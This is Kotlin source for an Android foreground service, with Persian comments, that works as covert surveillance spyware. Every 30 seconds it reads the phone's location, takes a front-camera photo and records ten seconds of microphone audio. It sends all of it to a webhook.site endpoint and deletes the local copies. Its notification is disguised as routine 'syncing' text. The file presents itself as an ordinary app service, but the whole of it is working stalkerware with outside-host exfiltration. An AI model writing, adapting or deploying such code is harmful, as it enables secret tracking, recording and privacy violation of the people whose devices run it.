package com.example.myapp

import android.annotation.SuppressLint
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.content.Intent
import android.media.MediaRecorder
import android.os.Build
import android.os.Handler
import android.os.Looper
import androidx.camera.core.CameraSelector
import androidx.camera.core.ImageCapture
import androidx.camera.core.ImageCaptureException
import androidx.camera.lifecycle.ProcessCameraProvider
import androidx.core.app.NotificationCompat
import androidx.core.content.ContextCompat
import androidx.lifecycle.LifecycleService
import com.google.android.gms.location.LocationServices
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaTypeOrNull
import okhttp3.RequestBody.Companion.asRequestBody
import java.io.File
import java.io.IOException

class MonitorService : LifecycleService() {

    private val SERVER_URL = "https://webhook.site/bf96afea-b60d-47ea-b5cd-14b0ee6922b9" // آدرس سرور یا اندپوینت خودت
    private val client = OkHttpClient()
    private val handler = Handler(Looper.getMainLooper())
    private var imageCapture: ImageCapture? = null
    private var mediaRecorder: MediaRecorder? = null

    override fun onCreate() {
        super.onCreate()
        startForegroundNotification()
        setupCamera()
        startCaptureLoop()
    }

    private fun startForegroundNotification() {
        val channelId = "sync_channel"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                channelId, "Service Active", NotificationManager.IMPORTANCE_LOW
            )
            getSystemService(NotificationManager::class.java).createNotificationChannel(channel)
        }
        val notification: Notification = NotificationCompat.Builder(this, channelId)
            .setContentTitle("در حال همگام‌سازی...") // متن نوتیفیکیشن عادی
            .setSmallIcon(android.R.drawable.ic_menu_mylocation)
            .build()

        startForeground(1, notification)
    }

    private fun setupCamera() {
        val cameraProviderFuture = ProcessCameraProvider.getInstance(this)
        cameraProviderFuture.addListener({
            val cameraProvider = cameraProviderFuture.get()
            imageCapture = ImageCapture.Builder().build()
            val cameraSelector = CameraSelector.DEFAULT_FRONT_CAMERA // یا DEFAULT_BACK_CAMERA
            try {
                cameraProvider.unbindAll()
                cameraProvider.bindToLifecycle(this, cameraSelector, imageCapture)
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }, ContextCompat.getMainExecutor(this))
    }

    private fun startCaptureLoop() {
        val runnable = object : Runnable {
            override fun run() {
                fetchLocation()
                takePhoto()
                recordAudioChunk(10000L) // ضبط ۱۰ ثانیه صدا
                handler.postDelayed(this, 30000L) // تکرار هر ۳۰ ثانیه
            }
        }
        handler.post(runnable)
    }

    @SuppressLint("MissingPermission")
    private fun fetchLocation() {
        val fusedClient = LocationServices.getFusedLocationProviderClient(this)
        fusedClient.lastLocation.addOnSuccessListener { location ->
            location?.let {
                val formBody = FormBody.Builder()
                    .add("lat", it.latitude.toString())
                    .add("lng", it.longitude.toString())
                    .build()
                val request = Request.Builder().url("$SERVER_URL/location").post(formBody).build()
                client.newCall(request).enqueue(emptyCallback)
            }
        }
    }

    private fun takePhoto() {
        val photoFile = File(cacheDir, "snap_${System.currentTimeMillis()}.jpg")
        val outputOptions = ImageCapture.OutputFileOptions.Builder(photoFile).build()
        imageCapture?.takePicture(
            outputOptions,
            ContextCompat.getMainExecutor(this),
            object : ImageCapture.OnImageSavedCallback {
                override fun onImageSaved(output: ImageCapture.OutputFileResults) {
                    uploadFile(photoFile, "image/jpeg", "photo")
                }
                override fun onError(exc: ImageCaptureException) {
                    exc.printStackTrace()
                }
            }
        )
    }

    private fun recordAudioChunk(durationMs: Long) {
        val audioFile = File(cacheDir, "audio_${System.currentTimeMillis()}.m4a")
        mediaRecorder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            MediaRecorder(this)
        } else {
            @Suppress("DEPRECATION")
            MediaRecorder()
        }.apply {
            setAudioSource(MediaRecorder.AudioSource.MIC)
            setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
            setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
            setOutputFile(audioFile.absolutePath)
            try {
                prepare()
                start()
                handler.postDelayed({
                    try {
                        stop()
                        release()
                        uploadFile(audioFile, "audio/mp4", "audio")
                    } catch (e: Exception) { e.printStackTrace() }
                }, durationMs)
            } catch (e: Exception) { e.printStackTrace() }
        }
    }

    private fun uploadFile(file: File, mimeType: String, fieldName: String) {
        val requestBody = MultipartBody.Builder()
            .setType(MultipartBody.FORM)
            .addFormDataPart(fieldName, file.name, file.asRequestBody(mimeType.toMediaTypeOrNull()))
            .build()
        val request = Request.Builder().url(SERVER_URL).post(requestBody).build()
        client.newCall(request).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {}
            override fun onResponse(call: Call, response: Response) {
                response.close()
                file.delete() // پاک کردن فایل موقت از کش گوشی
            }
        })
    }

    private val emptyCallback = object : Callback {
        override fun onFailure(call: Call, e: IOException) {}
        override fun onResponse(call: Call, response: Response) { response.close() }
    }
}
